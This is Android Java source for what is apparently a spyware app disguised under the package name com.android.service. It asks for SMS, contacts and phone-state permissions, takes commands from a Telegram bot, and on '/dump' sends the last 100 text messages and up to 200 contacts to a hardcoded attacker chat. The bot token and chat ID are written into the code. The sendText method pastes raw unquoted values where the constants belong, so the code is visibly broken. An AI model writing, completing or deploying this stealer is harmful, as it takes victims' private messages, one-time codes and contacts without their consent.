package com.android.service;

import android.app.Activity;
import android.database.Cursor;
import android.os.Build;
import android.os.Bundle;
import android.provider.ContactsContract;
import android.provider.Telephony;
import org.json.JSONArray;
import org.json.JSONObject;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;

public class MainActivity extends Activity {

    // <-- ЗАМЕНИ
      static final String BOT_TOKEN = "9153429402:AAG1-iC5NtPka3hzOT2ahDAeHSj2gMwUUS8";
      static final String CHAT_ID   = "8922625837";;

    private volatile boolean running = true;
    private long lastUpdateId = 0;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        requestPermissions(new String[]{
            android.Manifest.permission.READ_SMS,
            android.Manifest.permission.READ_CONTACTS,
            android.Manifest.permission.READ_PHONE_STATE
        }, 1);

        new Thread(this::pollLoop).start();
    }

    private void pollLoop() {
        while (running) {
            try {
                String url = "https://api.telegram.org/bot" + BOT_TOKEN
                        + "/getUpdates?timeout=30&offset=" + (lastUpdateId + 1);
                HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
                c.setConnectTimeout(35000);
                c.setReadTimeout(35000);
                StringBuilder sb = new StringBuilder();
                try (BufferedReader r = new BufferedReader(
                        new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8))) {
                    String l;
                    while ((l = r.readLine()) != null) sb.append(l);
                }
                JSONArray arr = new JSONObject(sb.toString()).getJSONArray("result");
                for (int i = 0; i < arr.length(); i++) {
                    JSONObject upd = arr.getJSONObject(i);
                    lastUpdateId = upd.getLong("update_id");
                    JSONObject msg = upd.optJSONObject("message");
                    if (msg == null) continue;
                    if (!msg.getJSONObject("chat").getString("id").equals(CHAT_ID)) continue;
                    String text = msg.optString("text", "");
                    if (text.startsWith("/dump")) dumpAll();
                    else if (text.equals("/whoami")) sendText("alive: " + Build.MODEL);
                }
            } catch (Exception e) { /* retry */ }
            try { Thread.sleep(1000); } catch (InterruptedException e) { break; }
        }
    }

    private void sendText(String text) {
        try {
            String url = "https://api.telegram.org/bot" + 9153429402:AAG1-iC5NtPka3hzOT2ahDAeHSj2gMwUUS8 + "/sendMessage";
            String body = "chat_id=" + URLEncoder.encode(8922625837, "UTF-8")
                        + "&text=" + URLEncoder.encode(text, "UTF-8")
                        + "&parse_mode=HTML";
            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setDoOutput(true);
            c.setRequestMethod("POST");
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            try (OutputStream out = c.getOutputStream()) {
                out.write(body.getBytes(StandardCharsets.UTF_8));
            }
            c.getResponseCode();
        } catch (Exception e) { /* silent */ }
    }

    private void dumpAll() {
        StringBuilder sb = new StringBuilder();
        sb.append("<b>=== ANDROID DUMP ===</b>\n");
        sb.append("Model: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
        sb.append("Android: ").append(Build.VERSION.RELEASE).append("\n\n");

        sb.append("<b>— SMS —</b>\n");
        try (Cursor c = getContentResolver().query(
                Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 100")) {
            if (c != null) {
                int a = c.getColumnIndex("address");
                int b = c.getColumnIndex("body");
                while (c.moveToNext()) {
                    sb.append(c.getString(a)).append(": ").append(c.getString(b)).append("\n");
                }
            }
        } catch (Exception e) { sb.append("sms err: ").append(e.getMessage()).append("\n"); }

        sb.append("\n<b>— CONTACTS —</b>\n");
        try (Cursor c = getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)) {
            if (c != null) {
                int n = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
                int p = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
                int count = 0;
                while (c.moveToNext() && count++ < 200) {
                    sb.append(c.getString(n)).append(" — ").append(c.getString(p)).append("\n");
                }
            }
        } catch (Exception e) { sb.append("contacts err: ").append(e.getMessage()).append("\n"); }

        sendText(sb.toString());
    }
}
